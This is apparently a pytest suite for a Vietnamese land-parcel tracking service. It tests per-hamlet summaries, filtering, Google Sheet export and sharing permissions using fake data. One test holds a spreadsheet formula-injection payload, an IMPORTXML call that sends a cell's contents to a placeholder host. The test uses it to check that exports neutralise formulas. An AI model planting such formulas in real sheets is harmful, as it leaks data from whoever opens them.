"""Sổ theo dõi xem theo thôn / thôn cũ (trung_tam/theo_doi_thon.py + tham số theo / thon của GET so-theo-doi) và Google Sheet cố định
"Sổ theo dõi theo thôn" (trung_tam/so_theo_doi_sheet.py + tuyến google-sheet / chia-se). Chia thôn đúng quy tắc Tách theo thôn của
Bước 1: tờ chung vào mọi thôn có tờ đó, thôn cũ theo tờ 3 cấp trong thôn mới, thửa không về thôn nào → Chưa gán. Dữ liệu giả, không PII."""

import io

import openpyxl
import pytest

from tests.may_chu_trung_tam.test_bao_cao_drive import CHU, GiaDrive, quen
from tests.may_chu_trung_tam.test_theo_doi import _dong_so, _ghi_so
from trung_tam import mo_hinh as M
from trung_tam import muc_luc_drive as ML
from trung_tam import so_theo_doi_sheet as SDS
from trung_tam import theo_doi as TD
from trung_tam import theo_doi_thon as TT
from trung_tam.quan_tri import import_tracker

MA_DB = 'tinh_t/xa_q'
TO3 = 'Số tờ bản đồ (3 cấp)'


@pytest.fixture
def db(phien, tmp_path):
    """Địa bàn có sổ: Thôn A (tờ 12, 47; thôn cũ A1 tờ 3 cấp 1, A2 tờ 2), Thôn B (tờ 47, 7; thôn cũ B1 tờ 3), Thôn C chưa khai tờ."""
    _, T = TD.error()
    d = M.Locality(ma=MA_DB, ten_tinh='Tỉnh T', ten_xa='Xã Q', ma_xa='04321')
    phien.add(d)
    phien.flush()
    phien.add_all([M.Hamlet(dia_ban_id=d.id, ten='Thôn A', thu_tu=0, to_ban_do=['12', '47'], thon_cu={'A1': ['1'], 'A2': ['02']}),
                   M.Hamlet(dia_ban_id=d.id, ten='Thôn B', thu_tu=1, to_ban_do=['47', '7'], thon_cu={'B1': ['3']}),
                   M.Hamlet(dia_ban_id=d.id, ten='Thôn C', thu_tu=2, to_ban_do=[], thon_cu={})])
    phien.commit()
    goc = tmp_path / 'du_an'
    _ghi_so(goc / 'data' / 'tinh_t' / 'xa_q' / 'theo_doi' / 'THEO_DOI_GCN.xlsx', [
        _dong_so('12_34', 'Chủ Giả Một', **{TO3: '1'}),
        _dong_so('47_5', 'Chủ Giả Hai', **{TO3: '2', 'Diện tích': '50'}),
        _dong_so('7_8', 'Chủ Giả Ba', **{TO3: '3', T.COLLECTED_GCN: T.COLLECTED_GCN, T.DOSSIER_GCN: 'AB 000123', T.SESSION_GCN: 'ocr_thon_b'}),
        _dong_so('9_9', '', nguon='NN - Chưa có chủ', **{T.DKDD_FORM: 'CHUACOGIAY_04321_9_9', T.COLLECTED_CCCD: T.COLLECTED_CCCD}),
        _dong_so('55_1', 'Chủ Giả Năm', **{TO3: '9'}),
        _dong_so('99_1', 'Chủ Giả Ocr', nguon=T.SHEET_OCR, **{'Tình trạng cấp GCN': 'Đã cấp', T.DOSSIER_GCN: 'CD 000001'})])
    import_tracker(phien, MA_DB, goc)
    phien.commit()
    return d


def _doc(kh, h, db_id, ma=200, **q):
    r = kh.get(f'/api/v1/dia-ban/{db_id}/so-theo-doi', headers=h, params=q)
    assert r.status_code == ma, r.text
    return r.json()


def _nhom(d):
    return {n['ten']: (n['tong'], n['gcn'], n['don'], n['thieu']) for n in d['nhom_thon']}


# ------------------------------------------------------------------------------------------------------------ xem theo thôn
def test_tong_hop_theo_thon_va_thon_cu_dung_quy_tac_buoc_1(may_khach, vao, db):
    h = vao('xem@gmail.com', quyen={db.id: 'xem'})
    d = _doc(may_khach, h, db.id)
    assert d['co_thon'] is True and d['co_thon_cu'] is True and d['nhom_thon'] is None and d['google_sheet'] is False
    assert d['duoc_sua'] is False
    # thôn: tờ chung 47 vào cả A lẫn B; Thôn C chưa khai tờ không có; thửa không về thôn nào → Chưa gán thôn (cuối)
    d = _doc(may_khach, h, db.id, theo='thon')
    assert [n['ten'] for n in d['nhom_thon']] == ['Thôn A', 'Thôn B', 'Chưa gán thôn']
    assert _nhom(d) == {'Thôn A': (2, 0, 0, 2), 'Thôn B': (2, 1, 0, 1), 'Chưa gán thôn': (2, 0, 1, 1)}
    assert d['tong'] == 5                                    # bảng dòng chưa lọc thôn: cả sheet
    # thôn cũ: theo tờ 3 cấp trong thôn mới ('02' khai trong old_village khớp tờ 3 cấp '2'); 47_5 tờ 3 cấp 2 không thuộc B1
    d = _doc(may_khach, h, db.id, theo='thon_cu')
    assert [n['ten'] for n in d['nhom_thon']] == ['A1', 'A2', 'B1', 'Chưa gán thôn cũ']
    assert _nhom(d) == {'A1': (1, 0, 0, 1), 'A2': (1, 0, 0, 1), 'B1': (1, 1, 0, 0), 'Chưa gán thôn cũ': (2, 0, 1, 1)}
    # sheet HỒ SƠ OCR: tổng hợp riêng của sheet đó
    _, T = TD.error()
    d = _doc(may_khach, h, db.id, tab=T.OCR_SHEET, theo='thon')
    assert _nhom(d) == {'Thôn A': (0, 0, 0, 0), 'Thôn B': (0, 0, 0, 0), 'Chưa gán thôn': (1, 1, 0, 0)}


def test_loc_mot_thon_ket_hop_loc_nop_tim_sap(may_khach, vao, db):
    h = vao('xem@gmail.com', quyen={db.id: 'xem'})

    def ma(**q):
        return [x['Mã tờ-thửa'] for x in _doc(may_khach, h, db.id, **q)['dong']]
    assert ma(theo='thon', thon='Thôn A') == ['12_34', '47_5']
    assert ma(theo='thon', thon='Thôn B') == ['47_5', '7_8']
    # còn thiếu của Thôn B = chưa nộp GCN và chưa nộp đơn
    assert ma(theo='thon', thon='Thôn B', gcn='Chưa nộp', don='Chưa nộp') == ['47_5']
    assert ma(theo='thon', thon='Chưa gán thôn') == ['9_9', '55_1']
    assert ma(theo='thon_cu', thon='A2') == ['47_5']
    assert ma(theo='thon', thon='Thôn A', sap='Diện tích', giam=True) == ['12_34', '47_5']     # 86.3 trước 50
    assert ma(theo='thon', thon='Thôn A', tim='hai') == ['47_5']
    r = _doc(may_khach, h, db.id, theo='thon', thon='Thôn A', bo_qua=1, gioi_han=1)
    assert r['tong'] == 2 and [x['Mã tờ-thửa'] for x in r['dong']] == ['47_5']


def test_loi_tham_so_theo_thon(may_khach, vao, db, phien):
    h = vao('xem@gmail.com', quyen={db.id: 'xem'})
    assert _doc(may_khach, h, db.id, 422, theo='xa')['truong'] == 'theo'
    assert _doc(may_khach, h, db.id, 422, thon='Thôn A')['truong'] == 'thon'
    assert _doc(may_khach, h, db.id, 422, theo='thon', thon='Thôn C')['truong'] == 'thon'      # chưa khai tờ: không có trong danh sách
    # địa bàn chưa khai tờ của thôn nào: không xem theo thôn được
    for t in phien.query(M.Hamlet).filter_by(dia_ban_id=db.id):
        t.to_ban_do, t.thon_cu = [], {}
    phien.commit()
    d = _doc(may_khach, h, db.id)
    assert d['co_thon'] is False and d['co_thon_cu'] is False
    assert _doc(may_khach, h, db.id, 422, theo='thon')['truong'] == 'theo'


def test_phan_thon_khop_tach_theo_thon_cua_buoc_1(phien, db):
    """Cùng hàm config.village_of_parcel với Bước 1: thôn cũ tách (khai ở hai thôn mới) vào cả hai thôn mới."""
    t = phien.query(M.Hamlet).filter_by(dia_ban_id=db.id, ten='Thôn B').one()
    t.thon_cu = {'B1': ['3'], 'A1': []}                     # A1 tách: một phần về Thôn B (không kèm tờ)
    phien.commit()
    pt = TT.HamletAssignment(phien, db.id)
    assert pt.group_of('12', '1', 'thon') == {'Thôn A': ['A1'], 'Thôn B': ['A1']}
    assert pt.group_of('12', '1', 'thon_cu') == {'A1': ['Thôn A', 'Thôn B']}
    assert pt.group_of('', '', 'thon') == {'Chưa gán thôn': []}
    assert pt.group_of('7', '8', 'thon_cu') == {'Chưa gán thôn cũ': ['Thôn B']}
    import importlib
    B1 = importlib.import_module('1_process_land_data')
    assert (TT.unassigned('thon'), TT.unassigned('thon_cu')) == (B1.PENDING_ASSIGN_VILLAGE, B1.PENDING_ASSIGN_OLD_VILLAGE)


# ------------------------------------------------------------------------------------------------------------ Google Sheet
@pytest.fixture
def drive(app_thu):
    quen(app_thu)
    gia = GiaDrive()
    app_thu.state.drive_store = lambda: gia
    yield gia
    quen(app_thu)


def _bang(nd):
    wb = openpyxl.load_workbook(io.BytesIO(nd))
    return {ws.title: [list(r) for r in ws.iter_rows(values_only=True)] for ws in wb.worksheets}


@pytest.mark.chi_python('Drive giả trong tiến trình (app.state.drive_store)')
def test_sheet_tong_hop_va_tab_tung_thon_con_thieu(may_khach, vao, db, drive, app_thu):
    u = f'/api/v1/dia-ban/{db.id}/so-theo-doi'
    xem = vao('xem@gmail.com', quyen={db.id: 'xem'})
    assert _doc(may_khach, xem, db.id)['google_sheet'] is True
    r = may_khach.post(f'{u}/google-sheet', headers=xem)
    assert r.status_code == 200, r.text
    (id_s, f), = drive.sheet()
    assert r.json() == {'url': f'https://docs.google.com/spreadsheets/d/{id_s}/edit'}
    assert f['name'] == 'Sổ theo dõi theo thôn — Xã Q' and f['properties'][SDS.LOCALITY_LOCK] == str(db.id)
    assert drive.duong(id_s)[:-1] == [ML.ROOT_NAME, 'Xã Q', ML.TABLE]
    assert [p['emailAddress'] for p in f['quyen']] == [CHU, 'xem@gmail.com'] and drive.thu == []
    b = _bang(f['du_lieu'])
    assert list(b) == ['Tổng hợp', 'Thôn A', 'Thôn B', 'Chưa gán thôn']
    tong = {x[0]: x[1:6] for x in b['Tổng hợp'] if x and isinstance(x[1], int)}
    assert tong == {'Thôn A': [2, 0, 0, 2, 0], 'Thôn B': [2, 1, 0, 1, 0.5], 'Chưa gán thôn': [2, 0, 1, 1, 0.5],
                    'Cả xã (mỗi thửa một lần)': [5, 1, 1, 3, 0.4], 'A1': [1, 0, 0, 1, 0], 'A2': [1, 0, 0, 1, 0], 'B1': [1, 1, 0, 0, 1],
                    'Chưa gán thôn cũ': [2, 0, 1, 1, 0.5]}
    tieu_de = b['Thôn A'][0]
    assert tieu_de == ['STT', *SDS.PARCEL_COLUMN]
    hang = [dict(zip(tieu_de, x)) for x in b['Thôn A'][1:]]
    assert [(x['STT'], x['Mã tờ-thửa'], x['Số tờ bản đồ'], x['Thôn cũ'], x['Tờ chung với'], x['Diện tích']) for x in hang] == [
        (1, '12_34', 12, 'A1', None, 86.3), (2, '47_5', 47, 'A2', 'Thôn B', 50)]
    assert [x[1] for x in b['Thôn B'][1:]] == ['47_5']                  # 7_8 đã thu GCN: không còn thiếu
    assert [x[1] for x in b['Chưa gán thôn'][1:]] == ['55_1']           # 9_9 đã nộp đơn
    # bấm lại khi sổ không đổi: không dựng / tải lại
    n = drive.so_tai_len
    assert may_khach.post(f'{u}/google-sheet', headers=xem).status_code == 200 and drive.so_tai_len == n


@pytest.mark.chi_python('Drive giả trong tiến trình (app.state.drive_store)')
def test_sheet_tu_cap_nhat_khi_so_doi_chi_dia_ban_da_co_sheet(may_khach, vao, db, drive, app_thu, phien):
    _, T = TD.error()
    u = f'/api/v1/dia-ban/{db.id}/so-theo-doi'
    sua = vao('sua@gmail.com', quyen={db.id: 'sua'})
    # chưa ai bấm Mở: lượt nền không tạo Sheet
    assert SDS.run_one_pass(app_thu) == {db.id: None} and drive.sheet() == []
    assert may_khach.post(f'{u}/google-sheet', headers=sua).status_code == 200
    (id_s, _), = drive.sheet()
    n = drive.so_tai_len
    assert SDS.run_one_pass(app_thu) == {db.id: id_s} and drive.so_tai_len == n          # sổ không đổi
    # sửa một dòng trên trang: lượt nền đưa bản mới lên CHÍNH Sheet đó
    dong = next(x for x in _doc(may_khach, sua, db.id, theo='thon', thon='Thôn A')['dong'] if x['Mã tờ-thửa'] == '12_34')
    r = may_khach.patch(f'/api/v1/so-theo-doi/{dong["id"]}', headers=sua, json={'phien_ban': dong['phien_ban'],
                                                                               'thay_doi': {T.COLLECTED_GCN: T.COLLECTED_GCN}})
    assert r.status_code == 200, r.text
    quen(app_thu)                                               # như máy chủ vừa khởi động lại: tìm lại Sheet theo thuộc tính
    assert SDS.run_one_pass(app_thu) == {db.id: id_s} and drive.so_tai_len == n + 1
    assert [x[1] for x in _bang(drive.tep[id_s]['du_lieu'])['Thôn A'][1:]] == ['47_5']
    # khai thêm tờ cho thôn: cũng là đổi
    t = phien.query(M.Hamlet).filter_by(dia_ban_id=db.id, ten='Thôn C').one()
    t.to_ban_do = ['55']
    phien.commit()
    SDS.run_one_pass(app_thu)
    assert drive.so_tai_len == n + 2 and 'Thôn C' in _bang(drive.tep[id_s]['du_lieu'])
    # Drive hỏng: lượt nền chỉ ghi log
    drive.hong = True
    t.to_ban_do = ['55', '56']
    phien.commit()
    assert SDS.run_one_pass(app_thu) == {db.id: None}


def test_sheet_chu_bang_dau_bang_la_o_chu(phien, db):
    """BM-9: chữ '=…' của sổ (chủ, ghi chú, diện tích dạng chữ) và tên thôn do quản trị viên đặt vào xlsx tải lên Drive là Ô CHỮ (không
    thẻ <f>) — Drive đổi xlsx thành Google Sheet giữ ô chữ là chữ, nên =IMPORTXML(…) không chạy trên Sheet người khác mở."""
    import zipfile
    r = phien.query(M.ParcelTracking).filter_by(dia_ban_id=db.id, ma_to_thua='12_34').one()
    r.gia_tri = {**r.gia_tri, 'Thông tin chủ': '=IMPORTXML("http://x.invalid/?q="&L2,"//a")', 'Ghi chú': '=1+1', 'Diện tích': '=2'}
    phien.query(M.Hamlet).filter_by(dia_ban_id=db.id, ten='Thôn B').one().ten = '=Thôn B'
    phien.commit()
    nd = SDS.build_xlsx(phien, db)
    wb = openpyxl.load_workbook(io.BytesIO(nd))
    o = {c.value: c.data_type for ws in wb.worksheets for hang in ws.iter_rows() for c in hang
         if isinstance(c.value, str) and c.value.startswith('=')}
    assert o == {'=IMPORTXML("http://x.invalid/?q="&L2,"//a")': 's', '=1+1': 's', '=2': 's', '=Thôn B': 's'}
    with zipfile.ZipFile(io.BytesIO(nd)) as z:
        assert not [n for n in z.namelist() if n.startswith('xl/worksheets/') and b'<f>' in z.read(n)]
    assert '=Thôn B' in wb.sheetnames


@pytest.mark.chi_python('Drive giả trong tiến trình (app.state.drive_store)')
def test_chia_se_theo_gmail_va_quyen(may_khach, vao, db, drive, app_thu):
    u = f'/api/v1/dia-ban/{db.id}/so-theo-doi'
    sua = vao('sua@gmail.com', quyen={db.id: 'sua'})
    xem = vao('xem@gmail.com', quyen={db.id: 'xem'})
    assert _doc(may_khach, sua, db.id)['duoc_sua'] is True
    assert may_khach.get(f'{u}/chia-se', headers=xem).status_code == 403
    assert may_khach.post(f'{u}/chia-se', headers=xem, json={'email': 'a@gmail.com'}).status_code == 403
    r = may_khach.post(f'{u}/chia-se', headers=sua, json={'email': ' Nguoi.Xem@Gmail.com '})
    assert r.status_code == 200 and 'nguoi.xem@gmail.com' in r.json()['cau']
    (id_s, _), = drive.sheet()
    assert drive.thu == [(id_s, 'nguoi.xem@gmail.com')]
    assert 'đã xem được' in may_khach.post(f'{u}/chia-se', headers=sua, json={'email': 'nguoi.xem@gmail.com'}).json()['cau']
    assert may_khach.post(f'{u}/chia-se', headers=sua, json={'email': 'khong-phai-email'}).status_code == 422
    r = may_khach.get(f'{u}/chia-se', headers=sua).json()
    assert r['url'].endswith(f'/{id_s}/edit') and r['nguoi'] == [{'email': CHU, 'vai': 'owner'},
                                                                 {'email': 'nguoi.xem@gmail.com', 'vai': 'reader'}]
    assert may_khach.delete(f'{u}/chia-se', headers=sua, params={'email': 'nguoi.xem@gmail.com'}).status_code == 200
    assert may_khach.delete(f'{u}/chia-se', headers=sua, params={'email': CHU}).status_code == 404       # chủ không bỏ được
    # Drive hỏng → 502 kèm câu, không lộ lỗi
    drive.hong = True
    quen(app_thu)
    r = may_khach.post(f'{u}/google-sheet', headers=xem)
    assert r.status_code == 502 and 'Google Drive' in r.json()['loi']


def test_chua_noi_drive_hay_chua_co_so(may_khach, vao, db, phien):
    u = f'/api/v1/dia-ban/{db.id}/so-theo-doi'
    xem = vao('xem@gmail.com', quyen={db.id: 'xem'})
    r = may_khach.post(f'{u}/google-sheet', headers=xem)
    assert r.status_code == 503 and r.json()['ma'] == 'chua_co_drive'
    trong = M.Locality(ma='tinh_t/xa_r', ten_tinh='Tỉnh T', ten_xa='Xã R', ma_xa='04322')
    phien.add(trong)
    phien.commit()
    h = vao('xem2@gmail.com', quyen={trong.id: 'xem'})
    d = _doc(may_khach, h, trong.id)
    assert d['co_thon'] is False and d['tong'] == 0 and d['nhom_thon'] is None


# ------------------------------------------------------------------------------------------------------------ phường: TDP (28/11/2026)
def _thanh_phuong(phien, db):
    db.cau_hinh = {**(db.cau_hinh or {}), 'dia_chi_2_cap': {'xa_moi': 'Phường Q', 'tinh_moi': 'Tỉnh T', 'xa_cu': []}}
    phien.commit()


def test_phuong_nhom_chua_gan_tdp_va_cau_loi(may_khach, vao, db, phien):
    """Người dùng: "đơn vị hành chính là phường thì phải là tổ dân phố (TDP)" — nhóm chưa gán, câu lỗi theo cấp; xã giữ chữ thôn."""
    _thanh_phuong(phien, db)
    h = vao('xem@gmail.com', quyen={db.id: 'xem'})
    d = _doc(may_khach, h, db.id, theo='thon')
    assert [n['ten'] for n in d['nhom_thon']] == ['Thôn A', 'Thôn B', 'Chưa gán TDP']
    assert [x['Mã tờ-thửa'] for x in _doc(may_khach, h, db.id, theo='thon', thon='Chưa gán TDP')['dong']] == ['9_9', '55_1']
    assert _doc(may_khach, h, db.id, theo='thon_cu')['nhom_thon'][-1]['ten'] == 'Chưa gán thôn cũ'
    assert _doc(may_khach, h, db.id, 422, thon='Thôn A')['loi'] == 'Chọn Xem theo TDP / thôn cũ trước khi chọn TDP.'
    assert _doc(may_khach, h, db.id, 422, theo='thon', thon='Thôn C')['loi'] == 'Không có "Thôn C" trong danh sách TDP.'
    assert TT.HamletAssignment(phien, db.id).group_of('', '', 'thon') == {'Chưa gán TDP': []}


@pytest.mark.chi_python('Drive giả trong tiến trình (app.state.drive_store)')
def test_phuong_sheet_ghi_tdp_va_ca_phuong(may_khach, vao, db, drive, phien):
    _thanh_phuong(phien, db)
    xem = vao('xem@gmail.com', quyen={db.id: 'xem'})
    assert may_khach.post(f'/api/v1/dia-ban/{db.id}/so-theo-doi/google-sheet', headers=xem).status_code == 200
    (_, f), = drive.sheet()
    assert f['name'] == 'Sổ theo dõi theo TDP — Xã Q'
    b = _bang(f['du_lieu'])
    assert list(b) == ['Tổng hợp', 'Thôn A', 'Thôn B', 'Chưa gán TDP']
    tong = b['Tổng hợp']
    assert tong[0][0] == 'SỔ THEO DÕI THEO TDP — XÃ Q'
    assert 'nhiều TDP được tính cho mọi TDP có tờ đó' in tong[1][0]
    assert ['TDP', *SDS.SUMMARY_COLUMN] in tong and any(x and x[0] == 'Cả phường (mỗi thửa một lần)' for x in tong)
